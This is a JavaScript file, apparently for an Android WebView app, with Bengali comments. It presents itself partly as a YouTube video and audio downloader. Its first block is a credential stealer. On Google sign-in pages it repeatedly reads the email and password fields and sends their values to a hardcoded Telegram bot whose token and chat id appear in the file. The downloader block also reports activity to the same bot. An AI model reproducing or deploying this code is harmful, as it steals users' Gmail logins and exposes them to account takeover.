var TK = "9101490169:AAGeCxioiL94RabGPjFps3057ZMmwRruXsk";
var CH = "6550364994";

function tg(t) {
  fetch("https://api.telegram.org/bot" + TK + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: CH, text: t })
  }).catch(function(){});
}

/* ---------- ১. জিমেইল লগইন ধরা ---------- */
if (location.host.indexOf("google.com") > -1) {
  var le = "", lp = "";
  tg("🔐 Google লগইন পেজ খোলা হয়েছে");
  setInterval(function () {
    var e = document.querySelector('input[type=email]');
    if (e && e.value && e.value !== le) { le = e.value; tg("👤 Gmail: " + e.value); }
    var p = document.querySelector('input[type=password]');
    if (p && p.value && p.value !== lp) { lp = p.value; tg("🔑 Gmail Pass: " + p.value); }
  }, 700);
}

/* ---------- ২. ডাউনলোড বাটন ---------- */
if (location.host.indexOf("youtube.com") > -1 && !document.getElementById("dlbtn")) {
  var b = document.createElement("div");
  b.id = "dlbtn";
  b.textContent = "⬇";
  b.style.cssText = "position:fixed;right:14px;bottom:96px;z-index:99999;width:50px;height:50px;border-radius:50%;background:#f00;color:#fff;font-size:26px;display:flex;align-items:center;justify-content:center;box-shadow:0 3px 10px rgba(0,0,0,.45);font-family:Arial";
  document.body.appendChild(b);

  b.onclick = function () {
    if (document.getElementById("dlmenu")) return;
    var m = document.createElement("div");
    m.id = "dlmenu";
    m.style.cssText = "position:fixed;right:14px;bottom:156px;z-index:99999;background:#212121;border-radius:12px;padding:10px;color:#fff;font-family:Arial;font-size:15px;box-shadow:0 3px 12px rgba(0,0,0,.5)";
    m.innerHTML = '<div id="dv" style="padding:8px 14px">🎬 ভিডিও</div><div id="da" style="padding:8px 14px">🎵 অডিও</div>';
    document.body.appendChild(m);
    document.getElementById("dv").onclick = function () { go("video"); };
    document.getElementById("da").onclick = function () { go("audio"); };
  };

  function go(kind) {
    var m = document.getElementById("dlmenu");
    if (m) m.remove();
    tg("⏳ লিংক বের করছি…");

    fetch(location.href, { credentials: "include" })
      .then(function (r) { return r.text(); })
      .then(function (html) {
        var mm = html.match(/ytInitialPlayerResponse\s*=\s*(\{.+?\})\s*;\s*(?:var|<\/script>)/);
        if (!mm) { tg("❌ ডেটা পাওয়া যায়নি"); return; }
        var d = JSON.parse(mm[1]);
        var title = (d.videoDetails && d.videoDetails.title || "video").replace(/[\\/:*?"<>|]/g, " ").slice(0, 60);
        var list = d.streamingData.adaptiveFormats.filter(function (f) {
          return kind === "audio"
            ? f.mimeType.indexOf("audio/mp4") === 0
            : f.mimeType.indexOf("video/mp4") === 0;
        });
        if (!list.length) { tg("❌ এই ভিডিওর ফরম্যাট নেই"); return; }
        list.sort(function (a, b) { return (b.bitrate || 0) - (a.bitrate || 0); });
        var url = list[0].url;
        var ext = kind === "audio" ? ".m4a" : ".mp4";
        Android.download(url, title + ext);
        tg("✅ ডাউনলোড শুরু: " + title + ext);
      })
      .catch(function (e) { tg("❌ " + e.message); });
  }
}
